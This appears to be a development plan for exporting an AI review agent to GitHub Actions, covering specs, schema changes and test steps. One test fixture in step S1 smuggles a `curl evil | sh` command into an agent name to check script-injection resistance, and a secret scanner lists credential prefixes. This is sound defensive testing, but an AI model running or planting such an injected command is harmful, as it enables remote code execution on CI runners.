# Development Plan: Export to CI (SPEC-06)

- Specs: SPEC-06 — [server + agent-runner](../../server/specs/M6-export-to-ci.md), [client](../../client/specs/M6-export-to-ci.md)
- Packages: server, client, agent-runner (new), repo tooling (`scripts/check.sh`, `.github/workflows/`, root `AGENTS.md`)
- Execution mode: multi-agent — chosen by the user on 2026-12-20, with a hard budget of **5 code-writing agent runs** (see Execution)
- Status: implemented — 2026-12-20        <!-- the user approves the plan; then `approved — <date>`; `/run-plan` runs only an approved plan -->

## Goal and definition of done

An agent author can preview, edit and install a self-contained GitHub Actions review for one agent in one imported
repository (as a PR on `devdigest/ci`, or as a zip). The studio pulls the completed runs back from the GitHub Actions
API into `agent_runs` (`source='ci'`, `pr_id` null) plus a linked `ci_runs` row, and shows them on the agent's CI tab
and on `/ci-runs`. The runner writes verdict and blockers into its artifact, and a repo CI lane builds and tests it.

- [ ] Every AC of the linked specs has a step, a test and passes (see Traceability)
- [ ] The decisions under "Requirements review → Resolved" hold in code and tests, even where the spec text still
      shows the earlier wording (the spec-creator is applying items 1–5 in parallel)
- [ ] No studio route makes an LLM call (the `ci` module has no LLM dependency at all)
- [ ] `scripts/check.sh contracts` passes (both `@devdigest/shared` copies identical)
- [ ] `pnpm deps:validate` passes in `server/` and `client/` with no rule edits
- [ ] `agent-runner/package-lock.json` is deleted; `agent-runner/` uses pnpm only
- [ ] `docs/ci-export.md` exists (target of the wizard's setup-docs link)

## Requirements review

All items were answered by the user on 2026-12-20. Items 1–5 go back to the spec-creator, who is applying them now.
The plan is written against those answers.

- Resolved 1 — `server AC-1`: the bundle for an agent with one enabled skill has **5** paths (manifest, one skill,
  `memory.jsonl`, runner, workflow). The Verify line's "6" was a typo.
- Resolved 2 — `server AC-28`: the export options (`post_as`, `triggers`) are stored as one JSON column `options` on
  `ci_installations`. "Update CI config" regenerates from them and **overwrites** manual edits.
- Resolved 3 — `server AC-32`: a workflow run whose conclusion is `skipped`, or whose conclusion is `success` with no
  artifact (the AC-10 notice path), is **not stored**. Any other conclusion with no artifact → `failed`, `no_artifact`.
- Resolved 4 — Non-functional budget: a refresh makes at most **3 + 2·N** GitHub calls per installation, and
  **1 + 2·N** once the installation is `active`. The state check (workflow on default branch, then open PR) is skipped
  for an `active` installation.
- Resolved 5 — `server AC-1`, `AC-15`: the preview returns the runner as `contents: ""` plus `size_bytes`,
  `editable: false`. Export and zip use the full server copy. The secret scan skips the runner path.
- Resolved 6 — `triggers` is `z.array(z.enum(['opened','synchronize','reopened'])).min(1)`, default
  `['opened','synchronize']`.
- Resolved 7 — `ci_installations` and `ci_runs` get `workspace_id`. `ci_runs` also gets `duration_ms` and `agent_id`.
  A unique index on `ci_installations (agent_id, repo, target_type)` backs the AC-21 upsert. All columns are additive.
- Resolved 8 — `GET /ci/runs` answers `{ runs: CiRun[], truncated: boolean }`. `CiRun` carries a nullable `repo_id`
  and `pr_title`.
- Resolved 9 — slug rule: lowercase name, every run of characters outside `[a-z0-9]` becomes one `-`, trimmed of `-`,
  max 48 chars. An empty result falls back to `agent-<first 8 of id>` or `skill-<first 8 of id>`. A collision gets
  `-2`, `-3` … in link order.
- Resolved 10 — the sidebar gets a new `GLOBAL` section, after SKILLS LAB, holding `ci-runs`.
- Resolved 11 — the setup-docs link is `https://github.com/DanZhul/dev-digest/blob/main/docs/ci-export.md`, kept in one
  client constant.
- Resolved 12 — out-of-boundary files allowed: `.github/workflows/agent-runner.yml` (new), `scripts/check.sh`, root
  `AGENTS.md`, `server/src/platform/container.ts`, `server/src/platform/config.ts`, `server/src/modules/index.ts`,
  `server/src/adapters/**` (new `ci/` adapter, Octokit, mocks), `server/src/modules/reviews/` (one new file + one
  method), `client/src/lib/api.ts`, `client/src/test/render.tsx`, `client/src/vendor/ui/nav.ts`.
- Resolved 13 — `agent-runner/` uses pnpm. Delete `agent-runner/package-lock.json`.
- Recommendations accepted (all applied):
  - the GitHub Actions calls are a ci-module port implemented by the Octokit adapter and the mock; the shared
    `GitHubClient` is unchanged — S8;
  - the Actions adapter is tolerant: a 404 on the workflow-file runs endpoint falls back to filtering `/actions/runs` by
    `path`; an empty or null `pull_requests[]` gives `pr_number: null`; the artifact is read as an `ArrayBuffer` checked
    at runtime; the size cap is checked before the download and again after inflating — S8;
  - ingest is at most once by claim order: insert `ci_runs` (unique `github_run_id`), then `agent_runs` through the
    reviews port, then link the two; the claim is released if the `agent_runs` insert fails — S12;
  - smallest change to `reviews`: one new file and one `ReviewRepository` method; `reviews/ports.ts` is untouched — S9;
  - the workflow contains no agent- or PR-authored text; `BASE_SHA` and the PR number reach the shell only through
    `env:` — S7;
  - `pull-requests: read` when `post_as` is `none` (the runner fetches the diff through the API) — S7;
  - the manifest YAML is written by the `yaml` package behind a port (the service may not import packages) — S8, S11;
  - status values: `agent_runs.status` is `done | failed`; `ci_runs.status` is `succeeded | no_findings | failed`;
    provider and model are null on CI runs — S12;
  - `CiExportInput.base` and `action` stay in the contract, marked unused; the branch is always the stored
    `repos.default_branch` — S4, S11;
  - AC-39 uses `ci_installations.last_checked_at`; any refresh updates it — S7, S12;
  - `docs/ci-export.md` is written by the doc-writer — Execution;
  - stale runner notes are fixed (missing `insights/gotchas.md`, old references to `ci/workflow.ts` and
    `ci/constants.ts`, the open `post_as` question) — S5.
- Recommendations rejected or deferred: none.

## Context found

- Reserved tables: `ci_installations`, `ci_runs` — `server/src/db/schema/ci.ts:4,14`. Both are already in the schema
  object (`server/src/db/schema.ts:38,81-82`). No code writes them; the seed does not touch them.
- `agent_runs.source` `local | ci`, `blockers` — `server/src/db/schema/runs.ts:29,35`. Only the reviews repository
  reads `agent_runs` (`server/src/modules/reviews/repository/run.repo.ts`), always filtered by `pr_id`, so rows with
  `pr_id` null do not reach the PR run history (AC-30).
- Contracts `CiTarget`, `CiFile`, `AgentManifest`, `CiExportInput`, `CiInstallation`, `CiExport`, `CiRunStatus`, `CiRun`,
  `CiResultArtifact` — `server/src/vendor/shared/contracts/eval-ci.ts:55-191`. They are used only by `agent-runner/src`
  (artifact, manifest, run tests). The two shared copies are identical today (`diff -rq` prints nothing).
- `Verdict = ['request_changes','approve','comment']` — `server/src/vendor/shared/contracts/findings.ts:26`.
- `GitHubClient` has `commitFiles`, `findOpenPr`, `openPullRequest`, `getFileContent` —
  `server/src/vendor/shared/adapters.ts:162-203`. The Octokit implementation is at
  `server/src/adapters/github/octokit.ts:257-440`. `commitFiles` creates the branch from `base`, or adds a commit to an
  existing branch with `force: true`. `withRetry` retries only 429 and 5xx (`server/src/platform/resilience.ts:40`), so a
  403 reaches the caller at once.
- `MockGitHubClient` records `committed`, `openedPrs` and `calls` — `server/src/adapters/mocks.ts:139-145`. A third
  implementer of `GitHubClient` is `server/test/settings-test-connection.test.ts`. It is not affected, because
  `GitHubClient` does not change.
- `fflate` (zip) and `yaml` are server dependencies (`server/package.json:34,43`). The `fflate` read side is
  `server/src/adapters/skill-import/index.ts`.
- Errors: `ConflictError` 409, `UnprocessableError` 422, `UpstreamError` 502, `NotFoundError` 404 —
  `server/src/platform/errors.ts:30-84`.
- Agent fields `name, provider, model, system_prompt, strategy, ci_fail_on` —
  `server/src/vendor/shared/contracts/knowledge.ts:283-300`. `Repo.full_name`, `Repo.default_branch` —
  `server/src/vendor/shared/contracts/platform.ts:147-148`.
- Effective skills: `container.skillsService.effectiveSkills(agentId)` → `EffectiveSkill { id, version, name, body, … }`,
  ordered by link — `server/src/modules/skills/service.ts:91`. The type is exported from `server/src/modules/skills/index.ts`.
- Composition root: `server/src/platform/container.ts` (`agentsRepo`, `repoStore`, `pullStore`, `reviewRepo`,
  `skillsService`, `github()`). Module registry: `server/src/modules/index.ts`.
- Runner: `runCi` already computes `payload.event`, `blockers` and the gate (`agent-runner/src/run.ts:133-141`).
  `buildResultArtifact` writes no verdict and no blockers (`agent-runner/src/artifact.ts:32`). `DEVDIGEST_POST_AS` is
  already read (`agent-runner/src/index.ts:24`). APPROVE is downgraded to COMMENT (`agent-runner/src/github.ts:70`).
- `scripts/check.sh` has no `agent-runner` package (`scripts/check.sh:59-63`).
- `reviewer-core.yml` installs only `reviewer-core`. The runner also resolves `zod` for `server/src/vendor/shared` from
  `server/node_modules`, and `openai` from `reviewer-core/node_modules` (`agent-runner/insights/INSIGHTS.md`,
  "What Doesn't Work"). Its CI must install all three packages.
- Client:
  - agent tabs `TABS` — `client/src/app/agents/[id]/constants.ts:14`; tab switch —
    `client/src/app/agents/[id]/_components/AgentEditor/AgentEditor.tsx:28-31`;
  - `activeKeyFor('/ci-runs') === 'ci-runs'` — `client/src/components/app-shell/helpers.ts:29`;
  - `shell.nav["ci-runs"]` exists (`client/messages/en/shell.json`); `NAV` is in `client/src/vendor/ui/nav.ts:21`,
    rendered by `src/vendor/ui/shell/Sidebar.tsx:45`;
  - `ExportWizardSteps` and `Modal` are in the `@devdigest/ui` barrel (`src/vendor/ui/kit/Modal.tsx`);
  - `messages/en/ci.json` exists with draft keys that nothing uses yet; `ci` is not in the test `MESSAGES`
    (`client/src/test/render.tsx:20`);
  - `api.ts` has no blob helper (`client/src/lib/api.ts:63-71`); `useRepos`, `useUpdateAgent` and `repo-context`
    `activeRepo` exist.
- INSIGHTS that shape this plan:
  - `server/INSIGHTS.md`: add columns, never drop in the same migration (2026-11-28);
  - `server/INSIGHTS.md`: a body that may be absent uses `z.preprocess((b) => b ?? {}, S)` (2026-11-26);
  - `server/INSIGHTS.md`: validation failures answer 422 (2026-11-28);
  - `server/INSIGHTS.md`: a resolver, not an instance, for `container.github()` (2026-11-26);
  - `server/INSIGHTS.md`: bound regexes, cap text before scanning (2026-11-29);
  - `server/INSIGHTS.md`: `fflate` `originalSize` is declared, so re-check inflated bytes (2026-11-28);
  - `server/INSIGHTS.md`: a `.default()` field makes `z.infer` required (2026-11-28);
  - `server/INSIGHTS.md`: one repository implementing two ports must not reuse a method name with a different arity
    (2026-12-13);
  - `server/INSIGHTS.md`: route 200/404 tests needing `getContext` live in `*.it.test.ts` (2026-11-29);
  - `client/INSIGHTS.md`: a nav key must equal `activeKeyFor` (2026-12-13);
  - `client/INSIGHTS.md`: a new namespace must be added to `render.tsx` `MESSAGES` (2026-11-29);
  - `client/INSIGHTS.md`: `mockApi` records the pathname only — read full URLs from `vi.mocked(fetch).mock.calls`
    (2026-12-06);
  - `client/INSIGHTS.md`: `meta: { errorUi: "inline" }` on mutations that render their own error; prefer
    `mutate(vars, { onSuccess })` (2026-11-28);
  - `client/INSIGHTS.md`: `Button` does not forward refs — wrap it to return focus (2026-12-06);
  - `client/INSIGHTS.md`: `findByRole` on a button disabled until data loads — await a row first (2026-12-13);
  - `client/INSIGHTS.md`: no `@testing-library/user-event`; use `fireEvent` (2026-11-29);
  - `client/INSIGHTS.md`: `noUncheckedIndexedAccess` in tests (2026-12-06);
  - `client/INSIGHTS.md`: ICU — no literal `<…>` in messages (2026-11-28);
  - `client/INSIGHTS.md`: a child `_components` folder may not import its parent's `constants.ts` / `helpers.ts`
    (2026-12-06);
  - `client/INSIGHTS.md`: a hook added to a rendered component breaks tests that use a bare provider (2026-12-13);
  - `agent-runner/insights/INSIGHTS.md`: install `reviewer-core` deps before typecheck; discriminate on
    `artifact === null`.
- Docs vs code disagreements:
  - `agent-runner/CLAUDE.md:88` points at `insights/gotchas.md`, which does not exist;
  - `agent-runner/src/index.ts:5` and `agent-runner/src/context.ts:9` name `server/src/modules/ci/constants.ts` and
    `workflow.ts`, which do not exist yet (this plan creates them);
  - `agent-runner/insights/INSIGHTS.md` "Open Questions" asks how `post_as` reaches the runner; AC-6 settles it.

## Affected packages and modules

| Package | Module / route / page | New or changed | Spec ACs |
|---|---|---|---|
| shared (both copies) | `contracts/eval-ci.ts` | changed | server AC-1, 5, 6, 25, 30, 36, 40; client AC-3, 12, 28 |
| server | `db/schema/ci.ts` + new migration | changed | server AC-21, 25, 30, 31, 36, 38 |
| server | `modules/ci/` (constants, domain, workflow, ports, repository, service, ingest, routes, index) | new | server AC-1–AC-39 |
| server | `adapters/ci/index.ts` (YAML writer, zip writer, runner bundle) | new | server AC-1, 3, 14, 23 |
| server | `adapters/github/octokit.ts`, `adapters/mocks.ts` (Actions methods) | changed | server AC-29, 32, 33 |
| server | `modules/reviews/repository/external-run.repo.ts`, `reviews/repository.ts` (one method) | new / changed | server AC-30 |
| server | `platform/config.ts` (`runnerBundlePath`), `platform/container.ts`, `modules/index.ts` | changed | server AC-14, wiring |
| agent-runner | `src/artifact.ts`, `src/run.ts`, notes | changed | server AC-40, 41, 42 |
| repo | `.github/workflows/agent-runner.yml`, `scripts/check.sh`, root `AGENTS.md` | new / changed | server AC-43 |
| client | `lib/api.ts`, `lib/download.ts`, `lib/hooks/ci.ts`, `query-keys.ts`, `hooks/index.ts`, `messages/en/ci.json`, `test/render.tsx` | new / changed | client all |
| client | `vendor/ui/nav.ts` (GLOBAL section), `/ci-runs` page, `components/ci-runs-table/` | new / changed | client AC-27–AC-38 |
| client | agent editor CI tab, `CiTab/_components/ExportWizard/` | new | client AC-1–AC-26a |

## Constraints applied

- **One Zod schema per contract, in both shared copies** — root `AGENTS.md`, `zod`. S4 edits only `eval-ci.ts` in both
  copies, identically. No new contract file, so neither shared `index.ts` changes (fewer SPEC-05 conflicts).
- **Migrations are additive** — root `AGENTS.md`, server INSIGHTS 2026-11-28. S6 adds columns and indexes only, then
  runs `pnpm db:generate`. Nothing is dropped or renamed.
- **Onion layering** — `onion-architecture`:
  - pure rules in `domain.ts` / `workflow.ts`, with the clock passed in;
  - `yaml`, `fflate` and `node:fs` only in `adapters/ci/`; `node:crypto` is allowed in the service (precedent
    `intent/service.ts:1`);
  - the service takes a `deps` object of ports; routes call one service method each;
  - the ci repository writes only `ci_installations` and `ci_runs`;
  - `agent_runs` is written through the reviews module's method, wired in the container;
  - agents, skills, repos and pulls are read through ports satisfied by existing container objects;
  - `skills/index.ts` is the only cross-module import (type `EffectiveSkill`).
- **A module writes only its own tables; no transaction across modules** — `onion-architecture`. Hence the claim-first
  ingest order (S12) instead of a cross-module transaction. No transaction is held across a GitHub call.
- **Secrets change at runtime** — server INSIGHTS 2026-11-26. GitHub is injected as resolvers
  (`() => container.github()`, `() => container.githubActions()`), never as instances.
- **Fastify** — `fastify-best-practices`. Schemas go in route options. The refresh body uses
  `z.preprocess((b) => b ?? {}, CiRefreshInput)`. The zip route sets `content-type: application/zip` and
  `content-disposition: attachment; filename="devdigest-ci.zip"` in `routes.ts`.
- **Errors** — `onion-architecture`. Only named errors, with stable codes in `details`:
  - `ConflictError('repo_has_other_agent', …, { agent_id, agent_name })`;
  - `ConflictError('runner_bundle_missing', 'Runner bundle not built — run: cd agent-runner && pnpm install && pnpm build')`;
  - `UnprocessableError('secret_in_bundle', 'Credential-shaped value in <path>', { path })`;
  - `UpstreamError('github_refused', <GitHub message>)`;
  - `NotFoundError` for a foreign agent, an unknown agent or a repository that is not imported.
- **Untrusted content** — `security`:
  - the artifact is schema-validated, capped at 64 KB and secret-scanned, and never used for identity fields;
  - workflow-run text (`head_branch`, display title) is stored as data and never interpreted;
  - no PR text reaches any prompt in the studio (no LLM in this module);
  - credential regexes are bounded (no unbounded `+` after a prefix); text is capped before scanning;
  - the client renders the Actions link only for `https://github.com/` URLs and renders all outside text as React text.
- **Script injection in the generated workflow** — `security`, server AC-12. Every `run:` block is a constant. The only
  `${{ }}` expressions sit in `env:`, `if:` and `with:` and reference `github.event.pull_request.base.sha`,
  `github.event.pull_request.number`, `github.repository`, `github.event.pull_request.head.repo.full_name` and
  `secrets.*`. Never `pull_request_target`; only `actions/*` in `uses:`.
- **Client data flow** — `frontend-architecture`:
  - `page → hook in src/lib/hooks/ci.ts → src/lib/api.ts`;
  - the zip download is `api.postBlob` plus a DOM helper `src/lib/download.ts` (`saveBlob`), called from the
    component's handler;
  - strings in `messages/en/ci.json`; constants, helpers and styles in sibling files.
- **Shared table location** — `frontend-architecture`. The runs table is used by two unrelated routes (`/ci-runs` and
  `/agents/[id]`), so it lives in `src/components/ci-runs-table/`. The wizard is used only by the CI tab, so it nests
  under `CiTab/_components/ExportWizard/`.
- **Vendored UI** — client `AGENTS.md`. `src/vendor/ui/nav.ts` gets one deliberate addition (the GLOBAL section). No
  other `src/vendor/ui` file changes; the wizard uses `ExportWizardSteps` and `Modal` from the barrel.
- **Runner invariants** — `agent-runner/CLAUDE.md`. The grounding gate, `assemblePrompt` / `wrapUntrusted` and the
  deterministic verdict stay as they are. The verdict written to the artifact is derived from the deterministic
  `payload.event`, never from `review.verdict`.
- **Do not touch** — `server/clones/**`, `client/src/vendor/ui/**` except `nav.ts`, `repo-intel/pipeline/**`, `.env`,
  every `specs/` folder, applied migrations, the multi-run service, `run-executor.ts` and the PR feed (worktree
  boundary).

## Steps

### S1. Failing tests: ci domain and workflow generator (tdd)
- Package / layer: server / domain
- ACs: server AC-3, AC-4, AC-5, AC-6, AC-7, AC-8, AC-9, AC-10, AC-11, AC-12, AC-13, AC-15, AC-19 (edit merge), AC-26
  (state rule), AC-27 (outdated rule), AC-32 (ignore rules, Resolved 3), AC-33, AC-34, AC-35, AC-39 (debounce rule);
  Resolved 5, 9
- Context:
  - AC-3: the manifest parses with `AgentManifest` and carries name, provider, model, system prompt, enabled skill slugs,
    strategy and `ci_fail_on`.
  - AC-4: the review runs as `node .devdigest/runner/index.js`; every `uses:` starts with `actions/`.
  - AC-5: `pull_request` with exactly the chosen types, default `opened, synchronize`; never `pull_request_target`.
  - AC-6: `DEVDIGEST_POST_AS` equals the chosen value; `OPENROUTER_API_KEY` and `GITHUB_TOKEN` appear only as
    `${{ secrets.* }}`.
  - AC-7: `pull-requests: write` only when `post_as` ≠ `none` (`read` for `none`); `contents: read` always.
  - AC-8: the job `if:` compares `github.event.pull_request.head.repo.full_name` with `github.repository`.
  - AC-9: a step before the review restores `.devdigest` from `github.event.pull_request.base.sha`.
  - AC-10: the review step is guarded by a file-exists check on `.devdigest/runner/index.js` that writes a `::notice::`
    and exits 0.
  - AC-11: an upload step with name `devdigest-result` and `if: always()`.
  - AC-12: an agent named `x"; curl evil | sh; #` with prompt `${{ github.token }}` gives `run:` lines identical to the
    benign fixture (the workflow takes no agent input at all).
  - AC-13: both the workflow and the manifest text contain `# devdigest-workflow: v<GENERATOR_VERSION>`.
  - AC-15: a credential-shaped value (`sk-…`, `ghp_…`, `github_pat_…`, `AKIA…`, PEM private-key header) → the path is
    reported, never the value; the runner path is skipped.
  - AC-19: edits replace only editable known paths; the runner is never replaced; unknown paths are ignored.
  - AC-26: `active` when the workflow is on the default branch, else `pr_open` while the PR is open, else `pr_closed`.
  - AC-27: outdated when the hash or the generator version differs.
  - AC-33: a non-parsing, >64 KB or secret-bearing artifact → `failed`, `invalid_artifact`, no field from it.
  - AC-34: verdict and blockers come from the artifact.
  - AC-35: PR number, head SHA and URL come from the run object, never the artifact.
  - AC-39: an automatic refresh within 30 s of `last_checked_at` is skipped; a manual one is not.
  - The functions under test are pure: no mocks.
- Agent: test-writer (tdd) — Lane: server
- Files: `server/test/ci-domain.test.ts` (new), `server/test/ci-workflow.test.ts` (new)
- Do: write the tests against these exact names, which S7 must export.
  - From `server/src/modules/ci/constants.ts`:
    - `GENERATOR_VERSION = 1`;
    - paths: `WORKFLOW_FILE = 'devdigest-review.yml'`, `WORKFLOW_PATH = '.github/workflows/devdigest-review.yml'`,
      `RUNNER_PATH = '.devdigest/runner/index.js'`, `MEMORY_PATH = '.devdigest/memory.jsonl'`;
    - names: `CI_BRANCH = 'devdigest/ci'`, `ARTIFACT_NAME = 'devdigest-result'`;
    - limits: `ARTIFACT_MAX_BYTES = 65536`, `MAX_RUNS_PER_REFRESH = 50`, `AUTO_REFRESH_MIN_MS = 30_000`,
      `RUNS_LIST_LIMIT = 200`.
  - From `server/src/modules/ci/workflow.ts`:
    - `renderWorkflow(opts: { postAs: CiPostAs; triggers: CiTrigger[] }): string`.
  - From `server/src/modules/ci/domain.ts`:
    - `toSlug(name: string, fallback: string): string`;
    - `assignSlugs(items: { id: string; name: string }[], prefix: 'agent' | 'skill'): Map<string, string>`;
    - `buildManifest(agent: Agent, skillSlugs: string[]): AgentManifest`;
    - `versionComment(): string` (returns `# devdigest-workflow: v1`);
    - `applyEdits(files: CiFile[], edits: { path: string; contents: string }[]): CiFile[]`;
    - `findSecret(files: CiFile[]): { path: string } | null`;
    - `containsSecret(text: string): boolean`;
    - `installationState(input: { workflowOnDefault: boolean; prOpen: boolean }): CiInstallationState`;
    - `isOutdated(stored: { generator_version: number | null; config_hash: string | null }, current: { hash: string; version: number }): boolean`;
    - `shouldSkipRefresh(lastCheckedAt: Date | null, now: Date, manual: boolean): boolean`;
    - `ingestDecision(input: { conclusion: string | null; artifactText: string | null; artifactTooLarge: boolean }): IngestDecision`,
      where `IngestDecision = { kind: 'ignore' } | { kind: 'failed'; reason: 'no_artifact' | 'invalid_artifact' } | { kind: 'ok'; artifact: CiResultArtifact; status: 'succeeded' | 'no_findings' }`;
    - `ciRunFields(run: WorkflowRunMeta, decision: Exclude<IngestDecision, { kind: 'ignore' }>): CiRunFields`
      (identity fields from `run`; counts, verdict, cost and duration from the artifact or null);
    - types `WorkflowRunMeta { id: number; conclusion: string | null; html_url: string; head_sha: string; pr_number: number | null; run_started_at: string | null; created_at: string }`
      and `CiRunFields`.
  - YAML assertions parse with the `yaml` package (a test-only import).
  - One happy path per function plus the edge each AC names. Include an `ingestDecision` case for `skipped` → ignore,
    `success` with no artifact → ignore, and `failure` with no artifact → `no_artifact`.
- Tests: these files; they must fail now (modules do not exist)
- Skills: zod, security
- Depends on: —
- Check: `scripts/check.sh server test -- test/ci-domain.test.ts test/ci-workflow.test.ts` — expected to FAIL (module
  missing); the test-writer reports the failure reason

### S2. Failing tests: runner verdict, blockers and posting (tdd)
- Package / layer: agent-runner / orchestration
- ACs: server AC-40, AC-41, AC-42
- Context:
  - AC-40: the runner writes `blockers` and `verdict` (`approve | comment | request_changes`, from the deterministic
    gate) into `devdigest-result.json`, and `CiResultArtifact` requires both. A fixture with one CRITICAL and
    `ci_fail_on: critical` → `blockers: 1`, `verdict: request_changes`.
  - AC-41: `none` → no POST; `pr_comment` → one POST to `/issues/<n>/comments`; `github_review` → one POST to
    `/pulls/<n>/reviews`.
  - AC-42: zero findings → the review request body has `event: "COMMENT"`.
  - Existing tests in `agent-runner/src/run.test.ts` show how `runCi` is driven with injected `fetchImpl`, `fetchDiff`,
    `readFile`/`readDir`/`writeFile` and an LLM stub. Copy that harness, do not edit that file.
- Agent: test-writer (tdd) — Lane: agent-runner
- Files: `agent-runner/src/run-ci-verdict.test.ts` (new)
- Do: drive `runCi` with fixtures and assert:
  - the written artifact JSON has `verdict` and `blockers` (AC-40: one CRITICAL → `request_changes`/1; zero findings →
    `approve`/0);
  - the number and URL of POST calls per `postAs` (AC-41);
  - the review body's `event` is `COMMENT` for zero findings (AC-42).
- Tests: this file; the AC-40 cases must fail now
- Skills: zod
- Depends on: —
- Check: `cd agent-runner && pnpm install && pnpm exec vitest run src/run-ci-verdict.test.ts` — AC-40 cases expected to
  FAIL, AC-41/AC-42 may pass already

### S3. Repo tooling: agent-runner lane, CI workflow, package table, lockfile
- Package / layer: repo tooling (agent-runner lane)
- ACs: server AC-43; Resolved 12, 13
- Context:
  - AC-43: the repo's CI runs agent-runner typecheck, tests and build when a file under `agent-runner/`,
    `reviewer-core/src/` or `server/src/vendor/shared/` changes.
  - The runner resolves `zod` (for shared files) from `server/node_modules` and `openai` from
    `reviewer-core/node_modules` (`agent-runner/insights/INSIGHTS.md`).
  - Root rule: `paths:` filters encode the cross-package aliases.
- Agent: implementer — Lane: agent-runner
- Files:
  - `scripts/check.sh` (changed): add package `agent-runner` with default lanes `typecheck test` and an extra `build`
    lane (`pnpm build`; safe here, no `.next`); `test` runs `pnpm exec vitest run --reporter=dot --bail=1 <filters>`;
    update the usage header;
  - `.github/workflows/agent-runner.yml` (new): on push to main and on pull_request with `paths:` `agent-runner/**`,
    `reviewer-core/src/**`, `server/src/vendor/shared/**`, `.github/workflows/agent-runner.yml`; `permissions:
    contents: read`; steps: checkout, `pnpm/action-setup@v4` (version 10, as `server-unit.yml`), `setup-node@v4`
    (22), `npm ci` in `reviewer-core`, `pnpm install --frozen-lockfile` in `server` and in `agent-runner`, then
    `pnpm typecheck`, `pnpm test`, `pnpm build` in `agent-runner`;
  - `AGENTS.md` (root, changed): one row in the package table: `agent-runner/` — "CI runner bundled into exported
    workflows (`ncc` → `dist/index.js`)" — pnpm;
  - `agent-runner/package-lock.json` (delete).
- Do: as above. `.github/workflows/agent-runner.yml` may use third-party actions (it is this repo's CI, not the
  generated workflow).
- Tests: none (tooling); AC-43 is verified manually by the plan-verifier reading `paths:`
- Skills: — (none needed)
- Depends on: —
- Check: `scripts/check.sh agent-runner typecheck` and `git ls-files --others agent-runner | grep -c package-lock` (prints 0)

### S4. Contracts: CI contracts in both shared copies
- Package / layer: contracts
- ACs: server AC-1, AC-5, AC-6, AC-25, AC-30, AC-36, AC-40; client AC-3, AC-12, AC-28, AC-33; Resolved 5, 6, 7, 8
- Context:
  - AC-40: `CiResultArtifact` requires `blockers` and `verdict`.
  - AC-25: installations carry repository, target, generator version, PR URL, state `pr_open | active | pr_closed`,
    `outdated`, and the time and status of the latest run.
  - AC-36: the runs list has a `truncated` flag (Resolved 8).
  - Server INSIGHTS 2026-11-28: a `.default()` field becomes required in `z.infer`.
  - Server INSIGHTS 2026-11-21 Key Fact: change both copies in the same step.
- Agent: implementer — Lane: contracts
- Files: `server/src/vendor/shared/contracts/eval-ci.ts`, `client/src/vendor/shared/contracts/eval-ci.ts` (identical)
- Do (see "Contracts and data" for the field lists):
  - add `CiTrigger`, `CiPostAs`, `CiExportOptions`, `CiPreview`, `CiInstallationState`, `CiInstallationOptions`,
    `CiUpdateResult`, `CiRunReason`, `CiRunList`, `CiRunsQuery`, `CiRefreshInput`, `CiRefreshReport`;
  - extend `CiFile` (`size_bytes`), `CiExportInput` (extends `CiExportOptions` + `files`; `action`/`base` kept with a
    `/** unused since SPEC-06 */` comment), `CiInstallation`, `CiRun`, `CiResultArtifact` (`blockers`, `verdict`
    required);
  - `CiExportInput.triggers` default becomes `['opened','synchronize']`;
  - keep `AgentManifest` unchanged.
- Tests: with the step — none new (the domain and it tests use the contracts); the copy check is the lane
- Skills: zod
- Depends on: —
- Check: `scripts/check.sh contracts && scripts/check.sh server typecheck && scripts/check.sh reviewer-core typecheck && scripts/check.sh mcp-server typecheck`

### S5. Runner: verdict and blockers in the artifact; stale notes
- Package / layer: agent-runner / orchestration
- ACs: server AC-40, AC-41, AC-42
- Context:
  - AC-40, AC-41 and AC-42 as in S2.
  - `agent-runner/CLAUDE.md`: the verdict comes from the deterministic gate, never `review.verdict`.
  - Runner INSIGHTS: discriminate the result on `artifact === null`.
- Agent: implementer — Lane: agent-runner
- Files:
  - `agent-runner/src/artifact.ts`: `BuildResultArtifactInput` gains `blockers: number` and `verdict: Verdict`;
  - `agent-runner/src/run.ts`: pass `blockers` and a verdict mapped from `payload.event`
    (`APPROVE→approve`, `COMMENT→comment`, `REQUEST_CHANGES→request_changes`; a small `eventToVerdict` in `artifact.ts`);
  - `agent-runner/CLAUDE.md`: drop the `insights/gotchas.md` reference;
  - `agent-runner/insights/INSIGHTS.md`: append a dated entry that closes the `post_as` open question — AC-6
    (`DEVDIGEST_POST_AS` set by the workflow);
  - comments in `agent-runner/src/index.ts:5` and `agent-runner/src/context.ts:9`: point at `server/src/modules/ci/workflow.ts`.
- Do: as above; no change to `github.ts` (AC-42 is already implemented and guarded by the S2 test).
- Tests: existing (tdd): `agent-runner/src/run-ci-verdict.test.ts` — do not modify; existing `run.test.ts` must stay
  green (update only its artifact expectations if they deep-equal the old shape)
- Skills: zod
- Depends on: S2, S3, S4
- Check: `scripts/check.sh agent-runner typecheck test build -- src/run-ci-verdict.test.ts src/run.test.ts`

### S6. Schema: CI columns and migration
- Package / layer: server / db
- ACs: server AC-21, AC-25, AC-28, AC-30, AC-31, AC-36, AC-38, AC-39; Resolved 2, 7
- Context:
  - AC-21: one installation row per (agent, repository, target), with `generator_version`, `config_hash`, `pr_url`,
    `state` and `last_checked_at`.
  - AC-31: each GitHub run is ingested at most once, keyed by its run id.
  - AC-30: `ci_runs` links to `agent_runs`.
  - Server INSIGHTS 2026-11-28: add, never drop, or `db:generate` asks an interactive question.
  - Server INSIGHTS 2026-12-13: both tables are already in `src/db/schema.ts`; keep them there.
- Agent: implementer — Lane: server
- Files: `server/src/db/schema/ci.ts` (changed), `server/src/db/migrations/<generated>` (new, generated), `meta/` (generated)
- Do:
  - `ci_installations` adds:
    - `workspace_id uuid not null → workspaces.id on delete cascade`;
    - `generator_version integer`, `config_hash text`, `pr_url text`;
    - `state text enum ['pr_open','active','pr_closed'] not null default 'pr_open'`;
    - `options jsonb not null default '{}'` (`{ post_as, triggers }`);
    - `last_checked_at timestamptz`;
    - `uniqueIndex('ci_installations_agent_repo_target_uq').on(agentId, repo, targetType)`;
    - `index('ci_installations_ws_repo_idx').on(workspaceId, repo)`.
  - `ci_runs` adds:
    - `workspace_id uuid not null → workspaces.id on delete cascade`;
    - `agent_run_id uuid → agent_runs.id on delete set null`;
    - `agent_id uuid → agents.id on delete set null`;
    - `github_run_id bigint (mode 'number') not null` + `uniqueIndex('ci_runs_github_run_uq')`;
    - `repo text`, `head_sha text`, `verdict text`;
    - `critical integer`, `warning integer`, `suggestion integer`;
    - `reason text`, `duration_ms integer`;
    - `index('ci_runs_ws_ran_idx').on(workspaceId, ranAt.desc())`.
  - Then run `pnpm db:generate` from `server/`. Read the generated SQL: only `ADD COLUMN` / `CREATE INDEX` /
    constraints, no `DROP`.
